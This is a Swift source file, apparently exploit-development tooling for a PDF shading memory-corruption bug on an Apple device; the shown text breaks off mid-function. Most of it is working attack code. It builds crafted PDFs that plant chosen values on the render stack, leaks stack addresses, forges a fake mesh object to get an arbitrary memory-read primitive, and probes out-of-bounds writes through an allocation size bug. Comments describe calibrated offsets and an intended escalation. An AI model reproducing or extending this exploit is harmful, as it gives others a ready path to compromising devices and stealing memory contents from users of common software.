// ShadingSelftest.swift — CVE-2026-112611 app-driven probe loop.
//
// The out-of-band extension route (pdfpreview → QuickLookUIExtension) is
// throttled to ~1 render per host generation, so primitive development moved
// in-process (pdfdraw path). The in-process frame map (verified on-device
// 2026-11-02): decode out[93] → [fp-0x120] params base, out[94] → [fp-0x118]
// triangle count, out[95] → [fp-0x110] mesh object (extension map: 95/96/97).
// The write loop stores [t,t,t,0] dwords at params+i*16.
//
// Why the app builds its own PDF: the escalation needs fp-relative stack
// addresses (fake mesh in the out-array) that only exist at render time.
//
// Value pipeline (bit-exact, mirrors gen_shading_sweep.py):
//   P = the 7th subnormal (bitPattern 7) = (1/255)^134 on this device
//   slot with target bits B: C0="0", C1=%.17f of Double(bitPattern:B)/P
//   (IEEE division of subnormals is correctly rounded → deterministic; 17
//   fractional places round-trip any normal-range C1 value)

import Foundation
import CoreGraphics
import UIKit

// MARK: - in-process fault capture
//
// A fake-mesh render that faults *is* the measurement, so catching the fault
// beats a relaunch per probe. sigsetjmp/siglongjmp are unavailable in Swift
// (returns_twice), so the trap lives in JBApp/FaultTrap.c:
// spby_catch_fault() runs a C callback with SIGSEGV/SIGBUS/SIGABRT/SIGILL
// trapped, and on a fault returns the signal number with si_addr available via
// spby_last_fault_addr(). The handler siglongjmps inside C, so the probe frame
// is still live and the dead draw frame below fp can then be read with
// vm_read_overwrite, which fails per qword instead of faulting again.
private final class DrawBox {
    let ctx: CGContext
    let page: CGPDFPage
    init(ctx: CGContext, page: CGPDFPage) {
        self.ctx = ctx
        self.page = page
    }
}

private func spbyDrawCallback(_ raw: UnsafeMutableRawPointer?) {
    guard let raw = raw else { return }
    let box = Unmanaged<DrawBox>.fromOpaque(raw).takeUnretainedValue()
    box.ctx.drawPDFPage(box.page)
}

enum ShadingGen {

    static let P = Double(bitPattern: 0x0000000000000007)  // (1/255)^134
    static let bpcCoord = 32
    static let bpcComp = 8

    /// Big-endian bit-packed vertex stream: rows × 2 vertices (x, y, param).
    static func packStream(rows: Int, param: UInt8) -> [UInt8] {
        var out = [UInt8]()
        var acc = UInt64(0)
        var nbits = 0
        func put(_ value: UInt32, _ width: Int) {
            for i in stride(from: width - 1, through: 0, by: -1) {
                acc = (acc << 1) | UInt64((value >> i) & 1)
                nbits += 1
                if nbits == 8 {
                    out.append(UInt8(acc & 0xff))
                    acc = 0
                    nbits = 0
                }
            }
        }
        for r in 0..<rows {
            let y = UInt32(0x10000000 + r * 0x10000000)
            put(UInt32(0x10000000), bpcCoord)
            put(y, bpcCoord)
            put(UInt32(param), bpcComp)
            put(UInt32(0x20000000), bpcCoord)
            put(y, bpcCoord)
            put(UInt32(param), bpcComp)
        }
        if nbits > 0 {
            out.append(UInt8((acc << (8 - nbits)) & 0xff))
        }
        return out
    }

    /// Exact fixed-point decimal (no exponent notation — PDF real syntax).
    static func fmtNum(_ v: Double) -> String {
        if v == 0 { return "0" }
        if v == v.rounded() && abs(v) < 1e15 {
            return String(Int64(v))
        }
        // Fixed-point PDF real syntax (no exponent). For tiny magnitudes the
        // fractional precision must cover the leading zeros so the value
        // round-trips to the same 64-bit pattern (e.g. a stack canary or a
        // pointer read as a subnormal double needs ~330 fractional digits).
        let a = abs(v)
        var prec = 17
        if a < 1.0 {
            let order = Int(floor(log10(a)))
            prec = max(17, 20 - order)
        }
        return String(format: "%.*f", prec, v)
    }

    /// slotBits: out-slot → target bit pattern (N-power construction by
    /// default: C0=0, C1=B/P). Slots in directC0Slots use the direct form
    /// C0=B, C1=0 instead, which carries huge-exponent finite doubles that
    /// B/P overflows; omitRange drops /Range so those values are not clamped.
    static func pdfData(r: Int, slotBits: [Int: UInt64], pad: Int,
                        directC0Slots: Set<Int> = [],
                        omitRange: Bool = false) -> Data {
        var c0 = [String](repeating: "1", count: r)
        var c1 = [String](repeating: "1", count: r)
        for (k, bits) in slotBits {
            precondition(k < r, "slot \(k) beyond R=\(r)")
            let d = Double(bitPattern: bits)
            if directC0Slots.contains(k) {
                precondition(d.isFinite, "direct C0 requires finite bits \(String(bits, radix: 16))")
                c0[k] = fmtNum(d)
                c1[k] = "0"
            } else {
                c0[k] = "0"
                c1[k] = fmtNum(d / P)
            }
        }
        let stream = packStream(rows: 2, param: 1)
        // A finite range wide enough not to clamp any finite double: the
        // direct-C0 path needs to carry canary/register bit patterns whose
        // double interpretation can exceed 1e30.
        let wide = String(format: "%.0f", 1e308)
        let rng = (0..<r).map { _ in "-" + wide + " " + wide }
            .joined(separator: " ")
        let shadingDict = "<< /ShadingType 5 /ColorSpace /DeviceGray "
            + "/BitsPerCoordinate \(bpcCoord) /BitsPerComponent \(bpcComp) "
            + "/VerticesPerRow 2 /Decode [0 200 0 200 0 1] "
            + "/Function 6 0 R /Length \(stream.count) >>"
        var funcDict = "<< /FunctionType 2 /Domain [0 1] /N 134 "
            + "/C0 [\(c0.joined(separator: " "))] "
            + "/C1 [\(c1.joined(separator: " "))]"
        if !omitRange { funcDict += " /Range [\(rng)]" }
        funcDict += " >>"
        var content = Data(" /Sh1 sh".utf8)
        content.append(Data(repeating: 0x20, count: pad))

        var out = Data("%PDF-1.7\n%\u{e2}\u{e3}\u{cf}\u{d3}\n".utf8)
        var offsets = [Int: Int]()
        func emit(_ num: Int, _ dict: String, _ stream: [UInt8]?) {
            offsets[num] = out.count
            out.append(Data("\(num) 0 obj\n".utf8))
            out.append(Data(dict.utf8))
            if let s = stream {
                out.append(Data("\nstream\n".utf8))
                out.append(contentsOf: s)
                out.append(Data("\nendstream\n".utf8))
            } else {
                out.append(Data("\n".utf8))
            }
            out.append(Data("endobj\n".utf8))
        }
        emit(1, "<< /Type /Catalog /Pages 2 0 R >>", nil)
        emit(2, "<< /Type /Pages /Kids [3 0 R] /Count 1 >>", nil)
        emit(3, "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] "
              + "/Resources << /Shading << /Sh1 5 0 R >> >> /Contents 4 0 R >>",
              nil)
        emit(4, "<< /Length \(content.count) >>", Array(content))
        emit(5, shadingDict, stream)
        emit(6, funcDict, nil)
        let xrefAt = out.count
        out.append(Data("xref\n0 7\n".utf8))
        out.append(Data("0000000000 65535 f \n".utf8))
        for i in 1...6 {
            if let off = offsets[i] {
                out.append(Data(String(format: "%010d 00000 n \n", off).utf8))
            } else {
                out.append(Data("0000000000 65535 f \n".utf8))
            }
        }
        out.append(Data(("trailer\n<< /Size 7 /Root 1 0 R >>\n"
                        + "startxref\n\(xrefAt)\n%%EOF\n").utf8))
        return out
    }
}

enum ShadingSelftest {

    /// Leak a stack address (deterministic fp-relative anchor): the address
    /// of a local in this frame. All stack pointers in the app shift by one
    /// uniform per-launch delta, so this anchor calibrates every fp-relative
    /// target in the construction.
    static func stackLeak() -> UInt64 {
        var anchor: UInt64 = 0
        return withUnsafePointer(to: &anchor) { ptr in
            UInt64(UInt(bitPattern: ptr))
        }
    }

    /// Full in-process probe: build the PDF with the given slot bits, draw it,
    /// save the bitmap, report. Returns before any crash so the SSH layer can
    /// still flush the report lines (the draw itself may kill the app — that
    /// outcome is read from the crash report, as always).
    static func run(baseBits: UInt64?, count: UInt64, baseSlot: Int,
                    meshBits: UInt64?, meshSlot: Int, r: Int, pad: Int,
                    saveBitmap: Bool) -> String {
        var lines: [String] = []
        let leak = stackLeak()
        lines.append(String(format: "stack leak: %#llx", leak))

        var slotBits = [Int: UInt64]()
        if let base = baseBits, baseSlot < r {
            slotBits[baseSlot] = base
            if baseSlot + 1 < r {
                slotBits[baseSlot + 1] = count
            }
        }
        if let mesh = meshBits, meshSlot < r {
            slotBits[meshSlot] = mesh
        }
        let data = ShadingGen.pdfData(r: r, slotBits: slotBits, pad: pad)
        let docDir = NSSearchPathForDirectoriesInDomains(
            .documentDirectory, .userDomainMask, true)[0]
        let pdfPath = docDir + "/shading_selftest.pdf"
        try? data.write(to: URL(fileURLWithPath: pdfPath))
        lines.append("pdf: \(pdfPath) (\(data.count) bytes)")

        // Journal the pre-draw state BEFORE drawing — the draw may kill the
        // process and the returned string never reaches the SSH layer. The
        // journal + the crash report's fp give the calibration offset
        // (shading_fp - leak) that makes fp-relative targets computable.
        let journalPath = docDir + "/shading_journal.txt"
        let df = DateFormatter()
        df.dateFormat = "yyyy-MM-dd HH:mm:ss"
        var j = df.string(from: Date())
        j += String(format: " leak=%#llx r=%d baseSlot=%d base=%@ count=%llu\n",
                    leak, r, baseSlot,
                    baseBits.map { String(format: "%#llx", $0) } ?? "-",
                    count)
        if let h = FileHandle(forWritingAtPath: journalPath) {
            h.seekToEndOfFile()
            h.write(Data(j.utf8))
            h.closeFile()
        } else {
            try? Data(j.utf8).write(to: URL(fileURLWithPath: journalPath))
        }

        guard let doc = CGPDFDocument(URL(fileURLWithPath: pdfPath) as CFURL),
              let page = doc.page(at: 1) else {
            return lines.joined(separator: "\n") + "\npdf: could not open\n"
        }
        guard let ctx = CGContext(
                data: nil, width: 200, height: 200, bitsPerComponent: 8,
                bytesPerRow: 0, space: CGColorSpaceCreateDeviceGray(),
                bitmapInfo: CGImageAlphaInfo.none.rawValue) else {
            return lines.joined(separator: "\n") + "\nno context\n"
        }
        ctx.drawPDFPage(page)
        lines.append("draw returned — SURVIVED")
        if saveBitmap, let img = ctx.makeImage() {
            let png = UIImage(cgImage: img).pngData()
            let pngPath = docDir + "/shading_bitmap.png"
            try? png?.write(to: URL(fileURLWithPath: pngPath))
            lines.append("bitmap: \(pngPath) (\(png?.count ?? 0) bytes)")
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// Sentinel calibration: distinct markers at slots baseSlot-2/-1/0 so
    /// the first faulting deref identifies the live frame map for this R.
    static func runSentinel(r: Int, topSlot: Int) -> String {
        var lines: [String] = []
        let leak = stackLeak()
        let fp = leak - 0x1068
        lines.append(String(format: "leak=%#llx fp(guessed)=%#llx r=%d top=%d",
                            leak, fp, r, topSlot))
        var slotBits = [Int: UInt64]()
        for k in 90...99 where k < r {
            slotBits[k] = 0x0000414100000000 + UInt64(k)
        }
        let data = ShadingGen.pdfData(r: r, slotBits: slotBits, pad: 100)
        let docDir = NSSearchPathForDirectoriesInDomains(
            .documentDirectory, .userDomainMask, true)[0]
        let pdfPath = docDir + "/shading_selftest.pdf"
        try? data.write(to: URL(fileURLWithPath: pdfPath))
        let journalPath = docDir + "/shading_journal.txt"
        let df = DateFormatter()
        df.dateFormat = "yyyy-MM-dd HH:mm:ss"
        var j = df.string(from: Date())
        j += String(format: " SENTINEL leak=%#llx r=%d top=%d markers=0x41410000005a..63\n",
                    leak, r, topSlot)
        if let h = FileHandle(forWritingAtPath: journalPath) {
            h.seekToEndOfFile()
            h.write(Data(j.utf8))
            h.closeFile()
        } else {
            try? Data(j.utf8).write(to: URL(fileURLWithPath: journalPath))
        }
        guard let doc = CGPDFDocument(URL(fileURLWithPath: pdfPath) as CFURL),
              let page = doc.page(at: 1) else {
            return lines.joined(separator: "\n") + "\npdf: could not open\n"
        }
        guard let ctx = CGContext(
                data: nil, width: 200, height: 200, bitsPerComponent: 8,
                bytesPerRow: 0, space: CGColorSpaceCreateDeviceGray(),
                bitmapInfo: CGImageAlphaInfo.none.rawValue) else {
            return lines.joined(separator: "\n") + "\nno context\n"
        }
        ctx.drawPDFPage(page)
        lines.append("draw returned — SURVIVED")
        return lines.joined(separator: "\n") + "\n"
    }

    /// Fake-mesh construction: build the fake mesh object inside the out
    /// array, point the mesh slot at it, and set records=TARGET / scale=1 /
    /// base=0 so the render loop's `ldr q0, [component]` derefs the target's
    /// raw qwords — the first invalid one becomes the fault address (the
    /// exfil channel). All addresses derive from the live stack leak:
    /// shading_fp = leak − 0x1068 (calibrated on-device).
    ///
    /// Layout (out[k] = [fp-0x120 + (k-95)*8]; verified map 081209/081446):
    ///   out[70] = fake+0x00 refcount 0 (cleanup ldadd -> -1, old 0 != 1, skip)
    ///   out[74] = fake+0x20 scale 1
    ///   out[77] = fake+0x38 base 0
    ///   out[79] = fake+0x48 inner bound 3
    ///   out[80] = fake+0x50 records = TARGET
    ///   out[95] = params base (scratch: out[60]'s address — writes land in
    ///             unused slots 60-65)
    ///   out[96] = count 3
    ///   out[97] = mesh pointer = fake = out[70]'s address = leak - 0x1e8-0x120
    static func runFakeMesh(readTarget: UInt64, count: UInt64,
                            fpOff: UInt64 = 0x840) -> String {
        var lines: [String] = []
        let leak = stackLeak()
        // fp_draw = leak - fpOff; 0x840 measured from crash x29 on this build
        // (fm6 fires 161700/161827/162021/162219/162805: leak-fp = 0x840).
        let fp = leak - fpOff
        // Verified map (marker renders 081209/081446): out[95] -> [fp-0x120]
        // params, out[96] -> [fp-0x118] count, out[97] -> [fp-0x110] mesh.
        // out[k] = [fp-0x120 + (k-95)*8].
        let fake = fp &+ UInt64(bitPattern: Int64((70 - 95) * 8)) &- 0x120
        let scratch = fp &+ UInt64(bitPattern: Int64((60 - 95) * 8)) &- 0x120
        lines.append(String(format: "leak=%#llx fp=%#llx fake=%#llx target=%#llx",
                            leak, fp, fake, readTarget))

        var slotBits = [Int: UInt64]()
        slotBits[70] = 0                     // fake+0x00 refcount (skip cleanup)
        slotBits[74] = 1                     // fake+0x20 scale
        slotBits[77] = 0                     // fake+0x38 base
        slotBits[79] = 3                     // fake+0x48 inner bound
        slotBits[80] = readTarget &- 0x30   // fake+0x50 records: the first
                                           // fake-driven deref is records[6]
                                           // (mesh flips after 2 triangles),
                                           // so shift back to read qword[0]
        slotBits[95] = scratch               // params base (scratch in out[60])
        slotBits[96] = count                 // triangle count
        slotBits[97] = fake                  // mesh pointer
        let data = ShadingGen.pdfData(r: 98, slotBits: slotBits, pad: 100)
        let docDir = NSSearchPathForDirectoriesInDomains(
            .documentDirectory, .userDomainMask, true)[0]
        let pdfPath = docDir + "/shading_selftest.pdf"
        try? data.write(to: URL(fileURLWithPath: pdfPath))

        // journal BEFORE the draw (the draw may kill us)
        let journalPath = docDir + "/shading_journal.txt"
        let df = DateFormatter()
        df.dateFormat = "yyyy-MM-dd HH:mm:ss"
        var j = df.string(from: Date())
        j += String(format: " FAKEMESH leak=%#llx fp=%#llx fake=%#llx target=%#llx\n",
                    leak, fp, fake, readTarget)
        if let h = FileHandle(forWritingAtPath: journalPath) {
            h.seekToEndOfFile()
            h.write(Data(j.utf8))
            h.closeFile()
        } else {
            try? Data(j.utf8).write(to: URL(fileURLWithPath: journalPath))
        }

        guard let doc = CGPDFDocument(URL(fileURLWithPath: pdfPath) as CFURL),
              let page = doc.page(at: 1) else {
            return lines.joined(separator: "\n") + "\npdf: could not open\n"
        }
        guard let ctx = CGContext(
                data: nil, width: 200, height: 200, bitsPerComponent: 8,
                bytesPerRow: 0, space: CGColorSpaceCreateDeviceGray(),
                bitmapInfo: CGImageAlphaInfo.none.rawValue) else {
            return lines.joined(separator: "\n") + "\nno context\n"
        }
        ctx.drawPDFPage(page)
        lines.append("draw returned — SURVIVED")
        if let img = ctx.makeImage() {
            let png = UIImage(cgImage: img).pngData()
            try? png?.write(to: URL(fileURLWithPath: docDir + "/shading_bitmap.png"))
            lines.append("bitmap saved")
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// Bisection harness: fm's verified plant set + fm2's extra plants
    /// (marker src window out[36..44], records pointing at it, sink marker).
    /// If this fires the fm control's bit-exact records-deref fault
    /// (0x147920, addr = readTarget bits), the fm2-only additions are clean
    /// and the poison is in fm2's own 79/80/95 changes. Any DEGRADE of the
    /// fingerprint to 0x1478e4/0x3ff0... means a fm2-only plant value
    /// corrupts the payload parse.
    static func runFakeMesh3(marker: UInt64, readTarget: UInt64, count: UInt64,
                             recordsSlot60: Bool = false, srcSlot36: Bool = false,
                             bound: UInt64 = 3, snap: Bool = false)
                             -> String {
        var lines: [String] = []
        let leak = stackLeak()
        let fp = leak - 0x998
        let fake = fp &+ UInt64(bitPattern: Int64((70 - 95) * 8)) &- 0x120
        let scratch = fp &+ UInt64(bitPattern: Int64((60 - 95) * 8)) &- 0x120
        func slot(_ k: Int) -> UInt64 {
            fp &+ UInt64(bitPattern: Int64((k - 95) * 8)) &- 0x120
        }
        lines.append(String(format: "leak=%#llx fp=%#llx fake=%#llx target=%#llx marker=%#llx",
                            leak, fp, fake, readTarget, marker))

        var slotBits = [Int: UInt64]()
        for k in 36...44 { slotBits[k] = marker }   // fm2-only: src window
        if srcSlot36 {
            slotBits[60] = slot(36)                 // fm5: fm2's src-window ptrs
            slotBits[61] = slot(36)
            slotBits[62] = slot(36)
        } else {
            slotBits[60] = scratch                  // fm3/fm4: scratch ptrs
            slotBits[61] = scratch
            slotBits[62] = scratch
        }
        for k in 63...67 { slotBits[k] = marker }   // fm2-only: records tail
        slotBits[70] = 0
        slotBits[74] = 1
        slotBits[77] = 0
        slotBits[79] = bound
        if recordsSlot60 {
            slotBits[80] = scratch                  // fm4: fm2-style records value
        } else {
            slotBits[80] = readTarget &- 0x30       // fm-verified records value
        }
        slotBits[85] = marker                       // fm2-only: sink window
        slotBits[95] = scratch
        slotBits[96] = count
        slotBits[97] = fake
        let data = ShadingGen.pdfData(r: 98, slotBits: slotBits, pad: 100)
        let docDir = NSSearchPathForDirectoriesInDomains(
            .documentDirectory, .userDomainMask, true)[0]
        let pdfPath = docDir + "/shading_selftest.pdf"
        try? data.write(to: URL(fileURLWithPath: pdfPath))

        let journalPath = docDir + "/shading_journal.txt"
        let df = DateFormatter()
        df.dateFormat = "yyyy-MM-dd HH:mm:ss"
        var j = df.string(from: Date())
        j += String(format: " FM%@ leak=%#llx fp=%#llx fake=%#llx target=%#llx marker=%#llx\n",
                    recordsSlot60 ? "4" : (srcSlot36 ? "5" : "3"), leak, fp, fake, readTarget, marker)
        if let h = FileHandle(forWritingAtPath: journalPath) {
            h.seekToEndOfFile()
            h.write(Data(j.utf8))
            h.closeFile()
        } else {
            try? Data(j.utf8).write(to: URL(fileURLWithPath: journalPath))
        }

        guard let doc = CGPDFDocument(URL(fileURLWithPath: pdfPath) as CFURL),
              let page = doc.page(at: 1) else {
            return lines.joined(separator: "\n") + "\npdf: could not open\n"
        }
        guard let ctx = CGContext(
                data: nil, width: 200, height: 200, bitsPerComponent: 8,
                bytesPerRow: 0, space: CGColorSpaceCreateDeviceGray(),
                bitmapInfo: CGImageAlphaInfo.none.rawValue) else {
            return lines.joined(separator: "\n") + "\nno context\n"
        }
        // FM5SNAP: pre-allocated heap sink so the post-draw scan borrows no
        // extra stack. Scans [fp-0x800, fp+0x50) qword-by-qword; two fires
        // with different markers diff offline into a write-field map.
        let snapCount = 266
        let snapBuf = UnsafeMutablePointer<UInt64>.allocate(capacity: snapCount)
        let snapBase = fp &- 0x800
        ctx.drawPDFPage(page)
        if snap {
            for i in 0..<snapCount {
                let addr = snapBase &+ UInt64(i * 8)
                let p = UnsafePointer<UInt64>(bitPattern: UInt(addr))
                snapBuf[i] = p != nil ? p!.pointee : 0
            }
            var j2 = String(format: " FM5SNAP leak=%#llx base=%#llx marker=%#llx\n",
                            leak, snapBase, marker)
            j2 += (0..<snapCount).map { String(format: "%#llx", snapBuf[$0]) }
                .joined(separator: " ") + "\n"
            if let h = FileHandle(forWritingAtPath: docDir + "/shading_journal.txt") {
                h.seekToEndOfFile()
                h.write(Data(j2.utf8))
                h.closeFile()
            } else {
                let existing = (try? String(contentsOfFile: docDir + "/shading_journal.txt")) ?? ""
                try? (existing + j2).write(toFile: docDir + "/shading_journal.txt", atomically: true, encoding: .utf8)
            }
        }
        snapBuf.deallocate()
        lines.append("draw returned — SURVIVED")
        return lines.joined(separator: "\n") + "\n"
    }

    /// FM2 write-proof: exploit the phase-2 record-copy loop's alloca
    /// size bug (cg_shading_type5_draw phase-2, 0x183d74774..0x183d749b8).
    ///   - [mesh+0x48] (bound) = 257 >= 0x101: both phase-2 allocas
    ///     (`csinc` size bug) collapse to 16 bytes even though the copy
    ///     loop still writes 72*(3*bound) bytes marching upward from the
    ///     record buffer base (x23 = fp-0x1a0).
    ///   - Per vertex the loop computes src = [mesh+0x38] +
    ///     [mesh+0x20]*records[3t+v] (planted scale=1, base=0), reads 16
    ///     bytes via `ldr q0,[src]` and stores at [x23 + 72*j].
    ///   - records[] = out[60..] with entries 0..2 = &out[36] (mapped);
    ///     out[36..44] = MARKER, so every copied qword is bit-exact marker.
    ///   - j=2 (triangle 0, vertex 2) stores the pair exactly at
    ///     [fp-0x110], overwriting the planted mesh pointer with MARKER.
    ///   - Triangle 1 reloads [fp-0x110] (0x183d748ec) and derefs
    ///     [marker+0x48] -> SIGSEGV READ at 0x41424344458e. If real
    ///     nColors >= 4 the dcopy lands MARKER at [fp-0x120] first and
    ///     triangle 1's `str wzr` faults WRITE at MARKER+0x1c instead —
    ///     either fault address proves the bit-exact frame write.
    /// After the draw returns (fm2 path survives), snapshot the draw-frame
    /// window [fp-0x800, fp+0x50) qword-by-qword into a heap buffer that was
    /// allocated BEFORE the draw, so the scan itself borrows no extra stack.
    /// Two runs with different MARKER values then diff offline and show
    /// exactly which frame offsets the phase-2 copy stores touched.
    static func runFM2Write(marker: UInt64 = 0x0000414243444546,
                            bound: UInt64 = 0x101,
                            paramsSlot: Int = 60,
                            count: Int = 3,
                            fpOff: UInt64 = 0x970,
                            spanBytes: Int = 0x4000,
                            safeRecords: Bool = false,
                            scanMode: Bool = false,
                            ptrScale: UInt64 = 1,
                            gradeMode: Bool = false,
                            markerCount: Int = 9,
                            rampCode: Int = -1,
                            rampMarkers: Bool = false,
                            meshScale: UInt64 = 1,
                            meshBase: UInt64 = 0,
                            recordsSlot: Int = 60,
                            recordsPtrRel: Int64 = 0,
                            recordsPtr: UInt64 = 0,
                            probe2: Bool = false,
                            recordVals: [UInt64]? = nil,
                            capBytes: Int = 0,
                            paramsBase: UInt64? = nil,
                            paramsBaseRel: Int64? = nil,
                            probeWrite: Bool = false,
                            probeOff: UInt64 = 0x2c,
                            slotOverrides: [Int: UInt64] = [:],
                            slotPtrOverrides: [Int: Int] = [:],
                            functionOutputs: Int = 98,
                            directC0Slots: Set<Int> = [],
                            omitRange: Bool = false) -> String {
        var lines: [String] = []
        let leak = stackLeak()
        // fp_draw = leak - fpOff, measured in-process: the C trap's ucontext
        // gives x29 at the fault, so `fpoff=` in the FM6FAULT line is the live
        // error (0 == exact). 0x970 is for this build's fm8 path; the earlier
        // 0x840 held before the fault-capture locals were added, and 0x998
        // before that. Re-check fpoff= after any edit to this function.
        let fp = leak &- fpOff
        // extended scan: spanBytes below fp to find VLA after frame resize
        let snapBase = fp &- UInt64(spanBytes)
        let snapCount = spanBytes / 8
        let snap = UnsafeMutablePointer<UInt64>.allocate(capacity: snapCount)
        // Calibrated for the extension map (channel 95 → fp-0x120 params base,
        // channel 97 → fp-0x110 mesh ptr). In-process frame is shifted -2 channels:
        // params base = channel 93 (fp-0x120), mesh ptr = channel 95 (fp-0x110).
        // For in-process callers, pass paramsSlot=93 to target the params base.
        func slot(_ k: Int) -> UInt64 {
            fp &+ UInt64(bitPattern: Int64((k - 95) * 8)) &- 0x120
        }
        let mesh = slot(70)
        // probeWrite: a heap buffer filled with a known per-dword pattern, with
        // out[95] planted at probeAddr-0x2c so the phase-2 span-2 store
        // `str wzr,[x22,#0xc]` writes a 4-byte zero at exactly probeAddr (low
        // dword of p0). Read back after the fault to prove a real, mapped,
        // absolute write landed at the chosen address A (plant A-0x2c).
        let probeQwords = 0x4000 / 8
        let probe = UnsafeMutablePointer<UInt64>.allocate(capacity: probeQwords)
        defer { probe.deallocate() }
        // Every qword is unique and every *dword* is non-zero
        // (0xdead_0000_0000_0000 | (0x1000 + index)) so a zeroing store can
        // never be confused with the fill; a readback then names the exact
        // dword any span store touched.
        for i in 0..<probeQwords { probe[i] = 0xdead_0000_0000_0000 | UInt64(0x1000 + i) }
        // The base is 0x40 bytes into the buffer so that the readback can
        // sample negative offsets (p-8..p-1) that are still pattern-filled:
        // a span-0/1 store landing *below* the base stays distinguishable.
        let probeAddr = UInt64(UInt(bitPattern: probe)) &+ 0x40
        let probeView = UnsafeMutablePointer<UInt64>(bitPattern: UInt(probeAddr))!
        lines.append(String(format:
            "leak=%#llx fp=%#llx mesh=%#llx recs=%#llx src=%#llx",
            leak, fp, mesh, slot(60), slot(36)))
        if probeWrite { lines.append(String(format: "probe=%#llx", probeAddr)) }

        var slotBits = [Int: UInt64]()
        if scanMode {
            // Frame scan: every out-slot gets a unique, finite, searchable
            // encoding (V_k = 0x1000+k as a subnormal double; C1 = V_k/P stays
            // finite). The captured dump then shows exactly where each slot
            // lands, so the out[] base is measured instead of assumed.
            for k in 0..<98 {
                slotBits[k] = UInt64(0x1000 + k)
            }
        }
        // Phase-2 copy-source window: out[36..44] all hold the marker
        // qword. records[0..2] point here, so each vertex copy
        // `ldr q0,[src]` (pc 0x183d74950) reads two marker doubles and the
        // x27-branch copies four more from [src+0x10..+0x30] — everything
        // the store side sees is the bit-exact marker.
        if !scanMode && !rampMarkers {
            for k in 36...44 { slotBits[k] = marker }
        }
        if !scanMode && rampMarkers {
            // Nine distinct, mapped sources: record i points eight bytes past
            // record i-1, so the 16-byte payload a vertex receives names the
            // record index that produced it. Every source is executable code,
            // so no fill can fault before the loop runs out of records.
            for k in 36...44 {
                slotBits[k] = 0x1934241a4 &+ UInt64(8 * (k - 36))
            }
        }
        if let rv = recordVals {
            // Explicit per-record sources: record i lives at out[36+i], so the
            // fill computes src[i] = BASE + SCALE*rv[i]. Lets a single fire
            // pick which vertex's copy faults (all-zero rv[i] -> far=0).
            for (i, v) in rv.prefix(9).enumerated() { slotBits[36 + i] = v }
        }
        if probe2 {
            // Span-start discriminator: out[45..50] = 0x1000 (unmapped) and
            // out[51] = 0xdeadbeef. With records = out[45] the first copy
            // reads records[0] at span 0 and records[6] at span 2, so `far`
            // says which span the loop actually starts from.
            for k in 45...50 { slotBits[k] = 0x1000 }
            slotBits[51] = 0x0000_0000_DEAD_BEEF
        }
        if gradeMode {
            // Graded probe: nine magnitudes in nine adjacent slots. One dump
            // then shows, per value, whether the array holds the raw bits
            // (A[k]) or the divided copy (A[k]/7), which pins down where the
            // divide-by-7 in the pipeline happens.
            let graded: [UInt64] = [
                0x0000000000001000,          // 4096
                0x0000000000010000,          // 65536
                0x0000000001000000,          // 2^24
                0x0000000040000000,          // 2^30
                0x0000000100000000,          // 2^32
                0x0000414243444546,          // 7.2e13 (known to divide)
                0x00007FFFFFFFFFFF,          // 2^47-1
                0x3FF0000000000000,          // 1.0 as bits
                0x42A2A537CA5CEF6E,          // already-divided marker
            ]
            for (i, v) in graded.enumerated() { slotBits[36 + i] = v }
            // fm12: how many of the nine leading slots carry the marker
            // instead of a graded value. 9 == fm10 (faults), 1 == fm11
            // (survives), so the threshold is somewhere between: it says
            // whether the phase-2 mesh lookup keys on a degenerate ramp.
            for i in 0..<max(0, min(9, markerCount)) { slotBits[36 + i] = marker }
        }
        // Records array: [mesh+0x50] = out[60]'s address; entries 0..2
        // (read as scale*entry+base = src pointers) must be mapped stack
        // addresses, kept identical so the fault address is unambiguous.
        // The array phase 2 reads is the *divided* copy: C1 = Double(bits)/7
        // (measured: plant 0x16ba69898 -> read 0x41c9f99d2f6db6db = that
        // value/7). So a record pointer X must be planted as 7*X, otherwise
        // the loop dereferences X/7 and faults on a nonsense address.
        if !scanMode {
            slotBits[60] = ptrScale &* slot(36)
            slotBits[61] = ptrScale &* slot(36)
            slotBits[62] = ptrScale &* slot(36)
        }
        // records[3..9]: not consumed by a benign single-triangle render; if
        // the count slot is not honoured the loop reaches records[6..8], so the
        // "safe" variant points those at the mapped src window instead of the
        // marker (survive → post-draw snapshot can map the phase-2 writes).
        if !scanMode {
            for k in 63...69 {
                slotBits[k] = ptrScale &* (safeRecords ? slot(36) : marker)
            }
        }
        // fake mesh at the PROVEN position out[70] (= fp-0x1e8), fields
        // out[70..82] = mesh+0x00..+0x60, exactly as the verified read.
        if !scanMode {
        slotBits[70] = 0                     // mesh+0x00 refcount (skip cleanup)
        slotBits[74] = meshScale             // mesh+0x20 scale (src = records[j])
        slotBits[77] = meshBase              // mesh+0x38 base (no offset)
        slotBits[79] = bound                // mesh+0x48 bound: >= 0x101 trips
                                            // both phase-2 size bugs; 0x100 =
                                            // correctly-sized control
        // records = out[recordsSlot] (fp-relative) by default. recordsPtrRel
        // != 0 instead makes [mesh+0x50] = fp+REL, i.e. the two-level form
        // src = base + scale * *(TARGET): plant a target address and the
        // fault `far` reports the qword stored there.
        slotBits[80] = recordsPtr != 0 ? recordsPtr
            : (recordsPtrRel != 0
                ? fp &+ UInt64(bitPattern: recordsPtrRel) : slot(recordsSlot))
        // harness slots (fp-relative, proven in the read): params base at
        // out[95] is the fm-proven params slot; sink moved to out[85] so
        // no params write clobbers markers/records at out[60..67].
        slotBits[85] = marker               // params sink region out[85..92]
        slotBits[95] = slot(paramsSlot)     // params base (fm6: slot(85) separates
                                            // from records at slot(60), fixing the
                                            // aliasing that degraded fm2)
        slotBits[96] = UInt64(count)        // triangle count (default 3)
        slotBits[97] = slot(70)             // mesh pointer planted at [fp-0x110]
        }
        // fm21: override the span-record base out[95] (= [fp-0x120], the value
        // the phase-2 loop reloads into x24 each span) with an arbitrary
        // 64-bit value. If the span store base is really out[95], `far` must
        // equal V (&+ 0xc + 16*span) instead of the slot() default.
        if let pb = paramsBase { slotBits[95] = pb }
        // fm21 rel-mode: plant out[95] relative to THIS call's leak, so the
        // span-write target is correct for the live launch without a prior
        // leak round-trip. V = leak + paramsBaseRel.
        if let rel = paramsBaseRel { slotBits[95] = leak &+ UInt64(bitPattern: rel) }
        if probeWrite { slotBits[95] = probeAddr &- probeOff }
        if rampCode >= 0 {
            // fm13: ramp-shape probe with a *detector* record pointer.
            // records[0] is forced to a small unmapped address, so if phase 2
            // runs at all the very first copy faults and `far` tells us both
